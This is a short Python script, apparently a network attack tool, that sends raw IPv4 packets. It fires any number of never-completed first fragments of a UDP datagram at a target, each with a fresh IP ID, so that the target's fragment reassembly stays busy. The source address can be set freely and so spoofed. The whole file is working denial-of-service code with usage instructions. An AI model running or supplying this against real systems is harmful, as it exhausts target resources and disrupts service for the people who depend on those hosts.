#!/usr/bin/env python3
"""Keep a reassembler busy: first fragments that are never completed.

  frag.py SRC DST COUNT    (run as root: a raw IP socket)

Sends COUNT first fragments (offset 0, more fragments set, 1,000 bytes
of a UDP datagram that claims 1,480) from SRC to DST, each with its own
IP identification, so each opens a reassembly of its own.
"""
import socket
import struct
import sys


def csum(b):
    s = sum(struct.unpack(f"!{len(b) // 2}H", b))
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return ~s & 0xFFFF


src, dst, count = sys.argv[1], sys.argv[2], int(sys.argv[3])
s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
payload = struct.pack("!HHHH", 40000, 9, 1480, 0) + bytes(992)
for i in range(count):
    hdr = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(payload),
                      0x4000 + i, 0x2000, 64, socket.IPPROTO_UDP, 0,
                      socket.inet_aton(src), socket.inet_aton(dst))
    hdr = hdr[:10] + struct.pack("!H", csum(hdr)) + hdr[12:]
    s.sendto(hdr + payload, (dst, 0))
print(f"frag.py: {count} first fragments sent")
